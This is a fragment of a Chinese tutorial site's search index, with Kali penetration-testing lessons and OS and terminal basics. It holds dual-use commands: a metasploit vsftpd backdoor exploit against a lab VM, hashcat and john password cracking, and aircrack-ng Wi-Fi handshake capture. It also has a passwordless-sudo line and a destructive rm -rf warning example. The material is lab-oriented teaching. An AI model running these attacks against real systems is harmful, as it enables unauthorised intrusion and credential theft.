  "k": " Kali 学习路线：从「装好了」到「会用」 装完 Kali 最大的问题是： 几百个工具，不知道从哪个点开。 这一篇在整条路的哪里 装好 Kali（第 2 篇） ↓ 会用它做一次扫描（第 3~6 篇） ← 你在这里 ↓ 能跑完整流程 + 写报告 一、先把三件事想清楚 问题 答案 Kali 是什么 Debian + 预装 600 多个安全工具的 发行版 装了就会渗透吗 不会 。工具是锤子，懂原理的人用记事本也能干活 能当日常系统吗 不建议。它是工具箱，不是家 二、学习顺序（别乱跳） ① 网络基础 IP / 端口 / 协议 ← 没这个，nmap 输出看不懂 ② 信息收集 nmap / whatweb / curl ③ Web 测试 burp / ffuf / sqlmap ← 岗位最多 ④ 漏洞利用 searchsploit / metasploit ⑤ 密码 hashcat / john ⑥ 报告 把发现写成能交付的文档 ::: warn 不要一上来就开 metasploit 不知道目标开了什么端口、跑什么版本，msf 的模块根本选不出来。 顺序反了，工具再强也没用。 ::: 三、四篇教程 篇 讲什么 学完能干什么 [第 2 篇：安装与环境](kali01 install.html) VirtualBox 装 Kali 有台能用的 Kali [第 3 篇：基本使用](kali02 b"
 },
 {
  "t": "第 2 篇：安装与环境",
  "s": "Kali 与渗透测试 · VirtualBox 装 Kali 实录",
  "u": "pages/kali01-install.html",
  "k": " 第 2 篇：安装 Kali（VirtualBox 实录） 本篇记录的是 真实装一遍的过程 ，包括踩过的两个坑。 一、先看配置要求 项 最低 建议 内存 2 GB 8 GB CPU 1 核 4 核 磁盘 20 GB 60 GB （动态分配） 显卡 默认 VBoxSVGA + 128 MB ::: tip 磁盘放哪 别放 C 盘 。装完工具集大概占 20 GB，放 D 盘更宽裕。 ::: 二、下载镜像 官方地址： https://www.kali.org/get kali/ 选 Installer Images （不要 Live 版，Live 不能持久保存）。 国内建议用镜像站，速度快十倍： https://mirrors.tuna.tsinghua.edu.cn/kali images/current/ https://mirrors.bfsu.edu.cn/kali images/current/ 下载完 一定校验 SHA256 ： bash Windows PowerShell Get FileHash kali linux 2026.3 installer amd64.iso Algorithm SHA256 和同目录 SHA256SUMS 里的值对比，一致才用。 三、创建虚拟机（命令行最快） powershell $vb = \"C:\\Program Files\\Oracle"
 },
 {
  "t": "第 3 篇：基本使用",
  "s": "Kali 与渗透测试 · 终端、sudo、换源、快照",
  "u": "pages/kali02-basics.html",
  "k": " 第 3 篇：Kali 基本使用 装好之后最该熟悉的不是工具，是 这个系统怎么用 。 一、桌面与终端 位置 用途 Applications 菜单 工具按分类列好了（01 信息收集、03 Web…） 终端 Ctrl+Alt+T 你 90% 的时间在这 文件管理器 和 Windows 差不多 右侧工作区 可以开多个虚拟桌面 二、四个必须记住的命令 bash sudo apt update 刷新软件列表（装东西前必做） sudo apt install 包名 装软件 ls / cd / cat 看、进、读 man 命令 看手册（按 q 退出） 三、权限：为什么老要 sudo bash whoami 我是谁 → kali sudo 命令 临时用管理员权限 sudo i 直接变成 root（危险，少用） ::: warn Kali 默认不用 root 登录 这是好事。 权限越高，手滑的破坏力越大。 用 sudo 相当于\"这一步我需要权限\"，系统会给你一次机会想清楚。 ::: 让 sudo 免密（可选） bash echo \"kali ALL=(ALL) NOPASSWD: ALL\" sudo tee /etc/sudoers.d/kali sudo chmod 440 /etc/sudoers.d/kali 自己的虚拟机里方便； 真实服务器别这么干 。 四、换源（国内必做） Kali 202"
 },
 {
  "t": "第 4 篇：信息收集",
  "s": "Kali 与渗透测试 · ss / nmap / whatweb / searchsploit",
  "u": "pages/kali03-info.html",
  "k": " 第 4 篇：信息收集（nmap 四件套） 渗透测试的第一步永远不是攻击，是 看清目标 。 一、为什么先做这个 不知道开什么端口 → 不知道跑什么服务 → 不知道该查什么漏洞 信息收集决定了后面所有选择。 二、 ss ：看本机开了哪些端口 bash ss tlnp 参数 作用 t TCP l 只看监听 n 显示端口号（不解析服务名） p 显示进程 LISTEN 0 128 0.0.0.0:22 users:((\"sshd\",pid=812)) LISTEN 0 128 127.0.0.1:631 users:((\"cupsd\",pid=901)) 地址 含义 0.0.0.0:22 所有网卡都能连（ 对外 ） 127.0.0.1:631 只有本机能连（ 对内 ） 三、 nmap ：从外面看目标 bash nmap sV 127.0.0.1 参数 作用 场景 sV 探测服务版本 最常用 sS SYN 半开（要 sudo） 快、不易留日志 p 22,80 指定端口 知道看什么 p 全部 65535 个 全面 A 版本+系统+脚本 信息最多，最慢 T4 加速 内网 sn 只探活 找在线主机 输出怎么读 PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 10.0p2 Debian 4 80/tcp open http nginx 1.24."
 },
 {
  "t": "第 5 篇：Web 测试",
  "s": "Kali 与渗透测试 · burp / ffuf / sqlmap / DVWA",
  "u": "pages/kali04-web.html",
  "k": " 第 5 篇：Web 测试入门 岗位最多、门槛最低、最实用的方向。 一、先搭靶场 DVWA 是最经典的入门靶场（故意做了一堆漏洞）： bash sudo apt install y docker.io sudo docker run d p 80:80 vulnerables/web dvwa 浏览器打开 http://127.0.0.1 ，默认账号 admin / password ， 进去后在 DVWA Security 里把难度调成 Low 。 二、burpsuite：抓包改包 Web 测试的核心工具。作用是 拦下浏览器和服务器之间的请求 ，让你随便改。 基本流程 ① 启动 burpsuite（菜单 03 Web Application Analysis） ② 浏览器设置代理 127.0.0.1:8080 ③ 打开 Proxy → Intercept is on ④ 在网页上随便点一下 → 请求被拦住 ⑤ 改参数（比如把 id=1 改成 id=2）→ Forward ::: tip 为什么它最重要 网页上看到什么，不代表服务器收到什么。 有了抓包，你才能看到隐藏字段、改价格、改 ID —— 这是\"手工测试\"的起点。 ::: 三、目录爆破：ffuf / gobuster 网站有隐藏路径（ /admin 、 /backup.zip ），你可以用字典去猜。 bash ffuf w "
 },
 {
  "t": "第 6 篇：漏洞利用",
  "s": "Kali 与渗透测试 · searchsploit / metasploit",
  "u": "pages/kali05-exploit.html",
  "k": " 第 6 篇：漏洞利用（searchsploit 与 metasploit） 从\"知道有洞\"到\"证明能打通\"，中间隔着一整套流程。 一、先划清界限 ::: danger 只在靶机上练 Metasploitable2 ：专门设计成有漏洞的虚拟机 DVWA ：Web 靶场 VulnHub / TryHackMe ：合法的练习平台 对任何 真实系统 做这一步，都可能构成犯罪。 ::: 二、searchsploit：先查有没有现成的 bash searchsploit apache 2.4 输出： Apache 2.4.x Denial of Service linux/dos/12345.py bash searchsploit w apache 2.4 给网页链接 searchsploit m 12345 拷脚本到当前目录 先读脚本再跑 —— 看看它需要什么参数、会做什么。 三、metasploit：利用框架 bash sudo msfconsole 进到 msf6 提示符后，流程永远是这四步： search 模块名 → use 模块 → set 参数 → run 举例（对 Metasploitable2） bash msf6 search vsftpd msf6 use exploit/unix/ftp/vsftpd_234_backdoor msf6 show options ms"
 },
 {
  "t": "第 7 篇：密码与哈希",
  "s": "Kali 与渗透测试 · hashcat / john / hydra",
  "u": "pages/kali06-password.html",
  "k": " 第 7 篇：密码与哈希 学这个不是为了\"盗号\"，是为了 理解密码为什么会被破 。 一、先分清两个东西 概念 是什么 能不能反推 加密 可逆，有密钥 有密钥就能 哈希 单向，固定长度 理论上不能，只能\"猜\" 网站存密码存的是 哈希 （比如 5f4dcc3b5aa765d61d8327deb882cf99 就是 password 的 MD5）。 所谓\"破解哈希\"，其实是 拿字典里的词一个个算，比对结果 。 二、hashcat：离线破解 bash 先认哈希类型 hashid '5f4dcc3b5aa765d61d8327deb882cf99' 字典攻击（ m 0 = MD5， a 0 = 字典模式） hashcat m 0 a 0 hash.txt /usr/share/wordlists/rockyou.txt 参数 意思 m 0 MD5（还有 1000=SHA1、1800=sha512crypt…） a 0 字典模式 a 3 掩码（暴力） show 看已破解结果 ::: tip 破解速度取决于三件事 1. 哈希算法 （MD5 比 bcrypt 快几百万倍） 2. 密码复杂度 （8 位纯数字几分钟，12 位混合要好几年） 3. 字典质量 ::: 三、john：另一种选择 bash john wordlist=/usr/share/wordlists/rockyou.txt hash."
 },
 {
  "t": "第 8 篇：无线测试",
  "s": "Kali 与渗透测试 · aircrack-ng 与虚拟机限制",
  "u": "pages/kali07-wireless.html",
  "k": " 第 8 篇：无线测试 这一篇先说结论： 虚拟机基本做不了 ，要用真机 + 外置网卡。 一、为什么虚拟机不行 无线测试需要网卡进入 监听模式（monitor mode） ，能抓到所有空口数据包。 条件 虚拟机 网卡能切监听模式 ❌ 虚拟机看到的是\"虚拟网卡\"，没有这个能力 能抓到管理帧 ❌ 能注入数据包 ❌ 必须：真实网卡 + 支持监听模式（常见芯片：Atheros AR9271、RTL8812AU） 。 二、aircrack ng 套件在干什么 工具 作用 airmon ng 把网卡切成监听模式 airodump ng 抓包，看周围有哪些 AP、哪些客户端 aireplay ng 注入包（强制客户端重连，抓握手包） aircrack ng 用握手包 + 字典离线破解 三、流程（概念，别在别人网络上跑） bash 1. 切监听模式 sudo airmon ng start wlan0 2. 扫描周围 AP sudo airodump ng wlan0mon 3. 锁定目标，抓握手包 sudo airodump ng c 6 bssid AA:BB:CC:DD:EE:FF w cap wlan0mon 4. 抓包到手后离线破解（这步在自己机器上做） aircrack ng w rockyou.txt cap 01.cap 四、法律边界（这里最严） ::: danger 三条铁律 1."
 },
 {
  "t": "第 9 篇：数字取证",
  "s": "Kali 与渗透测试 · autopsy / volatility / binwalk",
  "u": "pages/kali08-forensics.html",
  "k": " 第 9 篇：数字取证入门 渗透是\"找门进去\"，取证是\"从废墟里还原发生了什么\"。 一、取证的铁律：只读 ::: danger 第一原则 永远不要修改原始证据。 拿到磁盘镜像、内存文件、日志，第一件事是做 副本 ，所有分析都在副本上做。 改一个字节，证据就失去法律效力。 ::: 二、三个层次 层次 对象 工具 磁盘取证 硬盘镜像 dd / dcfldd / autopsy 内存取证 内存转储 volatility / volatility3 文件取证 单个文件 binwalk / foremost / exiftool 三、制作镜像 bash dd：最基础（慢，但到处都有） sudo dd if=/dev/sdb of=/evidence/disk.img bs=4M status=progress dcfldd：带进度和哈希校验，更专业 sudo dcfldd if=/dev/sdb of=/evidence/disk.img hash=sha256 hashlog=/evidence/hash.txt 哈希值就是\"证据完整性\"的证明 —— 之后每次分析前后都算一次比对。 四、binwalk：从固件里挖东西 bash binwalk firmware.bin 看里面嵌了什么 binwalk e firmware.bin 提取 做 IoT 安全时常用：拆固件找密码、找后门。 五、a"
 },
 {
  "t": "工具大全：588 个",
  "s": "Kali 与渗透测试 · 37 个分类，按功能查工具",
  "u": "pages/kali09-tools.html",
  "k": " 工具大全：588 个 Kali 工具速查 下面是 Kali 官方工具页的 完整分类清单 （数据抓自 kali.org/tools）。 常用工具加了中文一句话说明；没标注的去官网看详细用法。 共 588 个工具 · 37 个分类 ::: tip 怎么用这一页 按「我要做什么」找分类，别按名字找。 不知道自己该用哪个？先看 [第 4 篇：信息收集](kali03 info.html)。 ::: Host Information（3） 工具 说明 spiderfoot 自动化 OSINT 其它： metagoofil · spiderfoot cli Identity Information（7） 工具 说明 sherlock 按用户名查社交账号 其它： email2phonenumber · emailharvester · instaloader · linkedin2username · photon · tookie osint Network Information（8） 工具 说明 amass 子域名枚举 nmap 端口与服务扫描，入门第一工具 zenmap nmap 的图形界面 theHarvester 收集邮箱、子域名 其它： autorecon · dmitry · legion · unicornscan Network Information: DNS（6） 工具"
 },
 {
  "t": "计算机是怎么组成的",
  "s": "系统与底层 · CPU、内存、硬盘、显卡各干什么",
  "u": "pages/33-computer.html",
  "k": " 计算机是怎么组成的 一台电脑拆开，其实就是几块板子。 知道它们各干什么，很多问题就能自己想明白。 五大部件 部件 干什么 比方 CPU 执行指令、计算 大脑 内存 (RAM) 临时存放正在用的数据 桌面 硬盘 (SSD/HDD) 长期存放数据 抽屉 显卡 (GPU) 画图、并行计算 画师 主板 把这些连起来 地板和管道 CPU：它在忙什么 取指令 → 解码 → 执行 → 写回 这一套叫 指令周期 ，每秒重复几十亿次。 参数 意思 主频 每秒多少亿次（GHz） 核心数 能同时干几件事 线程数 逻辑上能并行的数量（超线程） 缓存 L1/L2/L3 离 CPU 最近的存储器，越小越快 ::: tip 为什么缓存这么重要 CPU 算一次只要 0.3 纳秒，但从内存取数据要 100 纳秒。 差 300 倍。 所以 CPU 里塞了几层缓存，把常用的数据就近放着。 ::: 内存 vs 硬盘 内存 硬盘 特点 快、断电就忘 慢、断电还在 容量 8~32 GB 512 GB ~ 几 TB 作用 运行中的程序 存文件、存系统 ::: warn 经典误解 「我 1 TB 硬盘，为什么开不了太多程序？」—— 开程序吃的是内存，不是硬盘。 ::: SSD 和 HDD SSD（固态） HDD（机械） 速度 快（几百 MB ~ 几 GB/s） 慢（100~200 MB/s） 噪音 无 有 寿命 有写入次数限制"
 },
 {
  "t": "二进制、编码与文件格式",
  "s": "系统与底层 · 乱码、压缩、为什么硬盘会缩水",
  "u": "pages/34-data.html",
  "k": " 二进制、编码与文件格式 所有文件本质上都是 一串 0 和 1 。区别只在「怎么解释这串数字」。 二进制与十六进制 二进制 1010 1100 十六进制 A C 十进制 172 为什么用十六进制？ 因为 4 位二进制正好对应 1 位十六进制， 看着短、不容易错 。 内存地址、颜色值（ FF5733 ）、MAC 地址，都用十六进制。 字符编码：文字怎么变成数字 编码 特点 ASCII 1 字节，只有英文和符号（0 127） GBK 中文 2 字节，Windows 中文版老编码 UTF 8 变长（1 4 字节）， 能表示全世界的字 Unicode 字符集标准，UTF 8 是它的一种实现 ::: warn 乱码的本质 「锟斤拷」「烫烫烫」——都是 用 A 编码保存、用 B 编码打开 的结果。 比如 GBK 保存的中文，用 UTF 8 打开，就是一堆问号方块。 ::: ::: tip 现在的规矩 新建任何文件都用 UTF 8。 唯一例外是 Windows 的 bat 脚本（要用 ANSI/GBK）。 ::: 一个汉字占多少字节 编码 字节数 UTF 8 通常 3 字节 GBK 2 字节 UTF 16 2 或 4 字节 图片格式 格式 特点 适合 JPG 有损压缩，体积小 照片 PNG 无损，支持透明 图标、截图 GIF 256 色，支持动画 简单动图 WebP 更小的体积 网页 SVG 矢"
 },
 {
  "t": "操作系统进阶",
  "s": "系统与底层 · 进程、线程、内存管理、文件系统",
  "u": "pages/35-os-deep.html",
  "k": " 操作系统进阶 进程、线程、内存管理、文件系统—— 这些词你天天听，但可能一直没搞清。 程序 vs 进程 程序 进程 是什么 硬盘上的文件 运行起来的实例 数量 一个 可以有很多个 比方 菜谱 正在做的那道菜 开三个浏览器窗口 = 一个程序，三个进程（或更多）。 进程 vs 线程 进程 线程 内存 各自独立 共享同一块 开销 大 小 通信 麻烦（要 IPC） 简单（直接读写变量） 崩溃影响 互不影响 一个崩全崩 ::: tip 一句话 进程是资源分配的单位，线程是 CPU 调度的单位。 ::: CPU 调度：只有一个 CPU，怎么同时跑几十个程序 靠 快速切换 ——每个进程跑几毫秒，然后换下一个。 切换的瞬间要保存现场（寄存器、程序计数器），这叫 上下文切换 。 所以「同时运行」是错觉，实际是 分时复用 。 内存管理：为什么程序不会互相踩 每个进程都以为自己独占内存，这叫 虚拟内存 。 程序里的地址（虚拟） → 页表映射 → 真实物理地址 好处： 进程之间隔离 内存不够时，可以把不用的页换到硬盘（swap） 程序不用关心真实地址 ::: warn 内存泄漏 程序申请了内存却不释放，越用越多，最后系统卡死。 这就是为什么浏览器开久了会变慢。 ::: 文件系统 系统 谁用 NTFS Windows ext4 Linux APFS macOS FAT32 / exFAT U 盘（跨平台）"
 },
 {
  "t": "磁盘与文件系统",
  "s": "系统与底层 · 空间去哪了、怎么扩容",
  "u": "pages/86-disk.html",
  "k": " 磁盘与文件系统 「C 盘又红了」—— 先看清楚是谁占的，再动手。 一、先理解空间去哪了 C 盘占用大致分四类： 类别 典型内容 能不能删 系统 Windows、系统文件 不能 程序 Program Files 用卸载 用户数据 桌面、下载、文档 能，但要搬 缓存临时 Temp、更新包、浏览器缓存 能，先清这个 ::: warn 最大的误区 \"我把软件都装 D 盘了，C 盘怎么还是满？\" 因为 C 盘和 D 盘是同一块物理硬盘的两个分区 ——程序装在 D，但缓存、更新、用户数据仍然往 C 写。 ::: 二、找出真正的\"黑洞\" Windows 自带工具不够快。推荐 WizTree ：扫描整块盘只要几秒，用色块显示谁最大。 手动也有办法： powershell 看每个一级目录多大 Get ChildItem C:\\ Directory ErrorAction SilentlyContinue ForEach Object { $s = (Get ChildItem $_.FullName Recurse File ErrorAction SilentlyContinue Measure Object Length Sum).Sum [PSCustomObject]@{ 目录 = $_.Name; GB = [math]::Round($s/1GB, 2) } } Sort Object"
 },
 {
  "t": "系统监控",
  "s": "系统与底层 · 卡的时候看哪里",
  "u": "pages/87-monitor.html",
  "k": " 系统监控：卡的时候，看哪里 \"电脑好卡\" 不是结论， \"磁盘 100% 但 CPU 只有 10%\" 才是。 一、先分清四种\"卡\" 现象 大概率原因 鼠标能动但点不动 某个程序卡住界面线程 整体反应慢、切窗口要等 内存不足，在换页 打开文件、保存特别慢 磁盘瓶颈 风扇狂转、发热 CPU 满载 四种卡法，解决方式完全不同。 二、任务管理器怎么看 Ctrl + Shift + Esc → 性能： 指标 正常 高了说明 CPU 空闲时 < 15% 有程序在狂算 内存 < 80% 开太多 / 泄漏 磁盘 空闲时 < 20% 老电脑头号瓶颈 GPU 波动 正常 ::: tip 磁盘 100% 是老电脑最常见的问题 任务管理器里磁盘长期 100%，但 CPU 不高—— 这就是该换 SSD 的信号。 换完体验像换了一台电脑。 ::: 三、找出具体是哪个程序 进程页签 → 点列头排序： 点\"CPU\" 排 → 谁在算 点\"内存\" 排 → 谁在吃内存 点\"磁盘\" 排 → 谁在读写 看到不认识的进程，右键 → 打开文件所在位置，看它在哪。 四、Linux 怎么看 bash top 实时，按 P 排 CPU，按 M 排内存 htop 更友好（推荐） free h 内存 df h 磁盘 uptime 负载 负载怎么看 load average: 0.5, 0.8, 1.2 三个数是 1 分钟、5 分钟、15"
 },
 {
  "t": "内存管理",
  "s": "系统与底层 · 虚拟内存、分页、缺页、泄漏",
  "u": "pages/131-memory.html",
  "k": " 内存管理 程序怎么\"以为\"自己独占内存？ 虚拟内存。 ::: tip 前置知识 先看 [操作系统进阶](35 os deep.html)、[计算机是怎么组成的](33 computer.html)。 ::: 一、问题：多个程序挤在一起 早期：程序直接操作物理内存。 程序 A 用了 0~1000 程序 B 用了 1001~2000 程序 C 想用 500 → 崩溃 问题 ：地址冲突、互相踩、没法保护。 二、解决：虚拟地址 程序里的地址（虚拟） → 页表 → 物理地址 每个进程都有 自己的一张页表 。 进程 A 的虚拟地址 0x1000 → 物理 0x5000 进程 B 的虚拟地址 0x1000 → 物理 0x9000 同一个虚拟地址，映射到不同物理位置。 程序就\"以为\"自己独占。 三、分页 把内存切成固定大小（常见 4KB）的 页 。 虚拟地址 = 页号 + 页内偏移 32 位 = 20 位 + 12 位（4KB = 2^12） 页表记录：虚拟页号 → 物理页框号。 多级页表 问题：32 位地址的页表太大了（几十 MB）。 解决： 多级 ，只给用到的部分分配。 页目录 → 页表 → 物理页 四、缺页中断 页不在内存里 （被换到硬盘了）： 1. CPU 访问 → 页表标记\"不在内存\" 2. 触发缺页中断 3. 系统从磁盘读回来 4. 更新页表 5. 重新执行那条指令 ::: warn"
 },
 {
  "t": "进程调度",
  "s": "系统与底层 · 上下文切换、五种调度算法",
  "u": "pages/132-schedule.html",
  "k": " 进程调度 单核 CPU 怎么\"同时\"跑几十个程序？ 靠快速切换。 ::: tip 前置知识 先看 [内存管理](131 memory.html)。 ::: 一、分时复用 A 跑 10ms → 保存现场 → 切到 B B 跑 10ms → 保存现场 → 切到 C ... 每秒切换几百次，人眼看不出来。 二、上下文切换 切换时要保存/恢复： 程序计数器（执行到哪了） 寄存器 栈指针 内存映射 这些叫\"上下文\"。 ::: warn 切换有成本 保存恢复要时间（几微秒）。 切换太频繁，真正干活的时间就少了。 ::: 三、进程状态 创建 ↓ 就绪 ←──────┐ ↓ ↖ │ 运行 ──→ 阻塞 ┘ ↓ 结束 状态 含义 就绪 万事俱备，等 CPU 运行 正在用 CPU 阻塞 等 I/O、等锁 结束 完事 四、常见调度算法 ① 先来先服务（FCFS） 排队，谁先来谁先跑。 问题：长任务堵住后面（ 护航效应 ）。 ② 短作业优先（SJF） 谁快谁先跑。 问题：长任务可能永远轮不到（ 饥饿 ）。 ③ 时间片轮转（RR） 每人跑一个时间片，轮流来。 时间片通常 10~100ms 优点 缺点 公平 切换开销大 响应快 时间片太小则效率低 ④ 优先级调度 优先级高的先跑。 问题：低优先级饿死 → 用\"老化\"（等待越久优先级越高）解决。 ⑤ 多级反馈队列（实际常用） 队列1（高优先级，时间片 8ms）"
 },
 {
  "t": "文件系统实现",
  "s": "系统与底层 · inode、硬链接、日志、删除原理",
  "u": "pages/133-fs-impl.html",
  "k": " 文件系统实现 一个文件存在磁盘上， 到底长什么样？ ::: tip 前置知识 先看 [磁盘与文件系统](86 disk.html)、[操作系统进阶](35 os deep.html)。 ::: 一、磁盘的物理结构 盘片 → 磁道 → 扇区（512B 或 4KB） 操作系统不直接管扇区，而是分成\"块\"（block，常见 4KB）。 二、inode：文件的\"身份证\" Linux 的 ext4 里，每个文件有一个 inode ，记录： 文件类型、权限 大小 创建/修改时间 数据块的位置（指针） 链接数 ::: tip 文件名不在 inode 里 文件名存在 目录 里，目录就是\"名字 → inode 号\"的映射表。 所以一个文件可以有多个名字（硬链接）。 ::: 三、数据块怎么找 inode 里有指针： 12 个直接指针 → 直接指向数据块 1 个一级间接指针 → 指向一个\"块表\" 1 个二级间接 → 表的表 1 个三级间接 → ... 小文件用直接指针，大文件用多级间接。 四、目录也是文件 目录 = 一张表 文件名 inode 号 a.txt 1024 b.txt 1025 所以\"打开文件\"其实是两步 ： 1. 在目录里找到文件名 → 拿到 inode 号 2. 按 inode 找到数据块 五、硬链接 vs 软链接 bash ln a.txt b.txt 硬链接（同一个 inode，两"
 },
 {
  "t": "从源码到运行",
  "s": "系统与底层 · 编译、链接、解释、构建",
  "u": "pages/134-compile.html",
  "k": " 从源码到运行 你写的 .py 、 .js 、 .c ， 怎么变成能跑的东西？ ::: tip 前置知识 先看 [二进制、编码与文件格式](34 data.html)、[编程语言地图](38 languages.html)。 ::: 一、三种执行方式 方式 例子 特点 编译 C、C++、Go、Rust 先翻译成机器码，再运行 解释 Python、Ruby、Shell 边读边执行 混合 Java、C 、JS 先编译成中间码，再由虚拟机执行 ::: tip 没有绝对的分界 Python 也会编译成 .pyc 字节码。 JS 引擎（V8）会做 JIT 编译。 \"编译 vs 解释\"更多是程度问题。 ::: 二、C 的完整流程 bash gcc hello.c o hello 背后四个阶段： hello.c ↓ 预处理（preprocess） 展开 include、 define hello.i ↓ 编译（compile） 变成汇编 hello.s ↓ 汇编（assemble） 变成机器码 hello.o ↓ 链接（link） 合并库，生成可执行文件 hello 阶段 工具 干什么 预处理 cpp 处理宏和头文件 编译 cc1 C → 汇编 汇编 as 汇编 → 机器码 链接 ld 合并目标文件和库 ::: tip 为什么要分四步 可以只编译不链接（ c ），加快大项目构建。 \"改一个文件只"
 },
 {
  "t": "网络操作系统与服务",
  "s": "系统与底层 · systemd、防火墙、上线清单",
  "u": "pages/173-network-os.html",
  "k": " 网络操作系统与服务 一台服务器上， 到底跑着什么？ 一、服务器和你的电脑有什么不同 你的电脑 服务器 界面 图形 多数没界面 位置 桌上 机房 / 云 看的人 你 没人，靠远程 关键 好操作 稳定、能远程、能恢复 所以服务器优先\"命令行 + 服务化\"。 二、常见的服务器系统 系统 特点 Ubuntu Server 文档多，新手友好 Debian 稳定、保守 Rocky / AlmaLinux CentOS 的继任者 Windows Server 图形化、AD 域 ::: tip 学哪个 Ubuntu Server 。资料最多，报错一搜就有。 学会一个，其他都是命令细节差异。 ::: 三、一台服务器上跑什么 ┌─────────────────────┐ │ nginx（80/443） │ ← 对外的入口 ├─────────────────────┤ │ 应用（Node/Python） │ ← 业务 ├─────────────────────┤ │ MySQL / Redis │ ← 数据 ├─────────────────────┤ │ systemd │ ← 管上面这些 └─────────────────────┘ 四、systemd：服务管家 bash systemctl start nginx 启动 systemctl status nginx 状态 systemc"
 },
 {
  "t": "虚拟化与云",
  "s": "系统与底层 · Type1/2、容器、K8s、成本",
  "u": "pages/174-virt-cloud.html",
  "k": " 虚拟化与云 一台电脑跑十个系统， 靠的都是虚拟化。 ::: tip 前置知识 先看 [虚拟机与快照](04 vm.html)、[Docker](23 docker.html)。 ::: 一、虚拟化的三种层次 类型 说明 例子 全虚拟化 完整模拟硬件 VMware、VirtualBox 半虚拟化 客户机知道自己在虚拟环境 Xen 容器化 共用内核，只隔离进程 Docker 二、Type 1 vs Type 2 Type 1（裸金属）：硬件 → Hypervisor → 虚拟机 Type 2（宿主）：硬件 → 操作系统 → Hypervisor → 虚拟机 类型 性能 例子 Type 1 高 ESXi、Proxmox、KVM Type 2 中 VirtualBox、VMware Workstation 云服务器基本都是 Type 1。 三、虚拟机怎么\"假装\"是硬件 CPU 虚拟化 ：硬件提供 VT x/AMD V 指令，让虚拟机指令直接跑。 内存虚拟化 ：每个虚拟机有自己的\"物理地址\"，再由一层映射。 IO 虚拟化 ：磁盘、网卡由 Hypervisor 代理。 四、虚拟机 vs 容器 虚拟机 容器 隔离级别 硬件级 进程级 启动 几十秒 秒级 体积 GB MB 内核 各自一个 共用 隔离强度 强 弱一些 ::: tip 一句话 虚拟机隔离的是\"机器\"，容器隔离的是\"进程\"。 ::: "
 },
 {
  "t": "终端是什么",
  "s": "终端 · 一行命令是怎么被执行的",
  "u": "pages/06-terminal.html",
  "k": " 终端是什么 一个只能打字、没有图标可点的窗口。听起来很原始，但它其实是 最直接的控制方式 。 一句话理解 你平时点图标做的每件事，背后都是一个命令。终端只是让你直接说出那个命令。 你习惯的方式 终端里的等价操作 双击 GIMP 图标 输入 gimp 打开文件管理器 输入 nautilus 或 xdg open . 把文件拖进回收站 输入 rm 文件名 看文件夹里有什么 输入 ls 一行命令是怎么执行的 核心只有一句： 一行 = 一个程序名 + 它的参数。 python3 fake malware.py ↑ ↑ 程序名 参数（给程序看的东西） 按回车之后，系统做三件事： 1. 找程序 ——去 PATH 列出的目录里找 python3 这个文件 2. 查权限 ——这个文件能不能执行 3. 执行 ——把它跑起来，把参数递过去 ::: tip 最常见的报错由此而来 command not found = 第一步没找到。要么名字拼错，要么根本没装。 ::: 提示符在告诉你什么 cs549@ubuntu test:~/lab$ ↑ ↑ ↑ ↑ 用户 机器名 目录 权限 ~ 表示「我的家目录」，也就是 /home/cs549 $ 结尾是 普通用户 ； 结尾是 root （管理员） 它随时告诉你：你是谁、在哪 拆解一条真实的命令 bash sudo docker run d name mysql"
 },
 {
  "t": "常用命令",
  "s": "终端 · 够用 90% 的 20 条命令",
  "u": "pages/07-commands.html",
  "k": " 常用命令 二十条命令，够你用 90% 的场景。不用背，用几次就记住了。 看你在哪、有什么 bash pwd 显示当前所在目录 ls 列出当前目录的文件 ls lh 带大小、带权限地列出 cd ~/lab 进入 lab 目录 cd .. 退回上一层 cd 回到上一个待过的目录 看文件内容 bash cat 说明.md 一次性打印全部内容 less 大文件.log 翻页看，按 q 退出 head 5 文件 看前 5 行 tail 5 文件 看后 5 行 tail f 日志 持续盯着日志（Ctrl+C 退出） 文件操作 bash cp 源 目标 复制 mv 源 目标 移动 / 改名 rm i 文件 删除（会问一次，安全些） mkdir 目录名 新建文件夹 touch 文件名 新建空文件 ::: danger 删除须知 Linux 的 rm 不进回收站 ，删了就没了。养成 rm i 的习惯，它会问你一次。 ::: 权限与系统 bash sudo 命令 以管理员身份执行 whoami 我是谁 id 我的用户 ID 和组 df h 磁盘还剩多少 free h 内存还剩多少 进程与网络 bash ps aux 看所有进程 ps aux grep 关键词 找特定进程 kill 进程ID 结束进程 ss lntp 看哪些端口在监听 ping 目标IP 测连通 软件管理（Ubuntu） bash s"
 },
 {
  "t": "权限与 root",
  "s": "终端 · sudo、# 和 $ 的意义",
  "u": "pages/08-permission.html",
  "k": " 权限与 root 提示符结尾的 $ 和 ，是 Linux 权限体系最直白的表达。 $ 和 符号 身份 能干什么 $ 普通用户 只能动自己的文件和部分系统设置 root （超级用户） 整台机器都能动，包括删掉系统 临时提权：sudo bash sudo apt update sudo = superuser do， 以管理员身份执行这一条命令 。它会问你的密码，之后几分钟内不再重复问。 ::: tip 记住这个语法 sudo 是 前缀 ，加在整条命令最前面，后面跟一个空格： bash ✅ sudo docker run ... ❌ docker run ... sudo ::: root 只管「这个系统」 这是最容易误会的地方： 你在哪 root 的管辖范围 小紫（虚拟机）里 这一台虚拟机。 碰不到你真实的电脑 小蓝（WSL）里 这个 Linux 实例。但通过 /mnt/c 能删 Windows 文件 Windows 管理员 真的整台电脑 物理电脑 └─ Windows 管理员 ← 最高 ├─ WSL root → 管这个 Linux 实例 └─ 虚拟机 root → 只管那台虚拟机 ::: danger 为什么特别提醒 WSL WSL 的 root 通过 /mnt/c 能以你的 Windows 用户身份读写文件。 bash rm rf /mnt/c/Users/cs549/Doc"
 },
 {
  "t": "报错怎么读",
  "s": "终端 · 看懂红字，别慌",
  "u": "pages/09-errors.html",
  "k": " 报错怎么读 报错不是骂你，是 线索 。看最后一行，通常就是答案。 通用读法 1. 看 最后一行 （真正的错误往往在最后） 2. 找关键词： error 、 failed 、 denied 、 not found 、 refused 3. 把原文复制下来 再搜，别凭印象描述 命令类 报错 意思 怎么办 command not found 没这个程序 拼错了，或没装 No such file or directory 没这个文件 路径错了，先 ls 看看 Permission denied 没权限 加 sudo ，或 chmod +x Is a directory 这是个文件夹 用 cd 而不是 cat Killed 被终止了 内存不够，或按了 Ctrl+C ::: tip 一个贴心功能 Linux 看你敲错命令，会去软件库里搜拼写相近的包： 找不到命令 \"text\"，您是不是要输入： \"texc\" \"next\" \"test\" ... ::: 网络类 报错 意思 怎么办 connection refused 对方没在听 服务没起，或被防火墙拦 Could not resolve host 域名解析失败 网络不通，或 DNS 有问题 i/o timeout 超时 网络慢或被墙 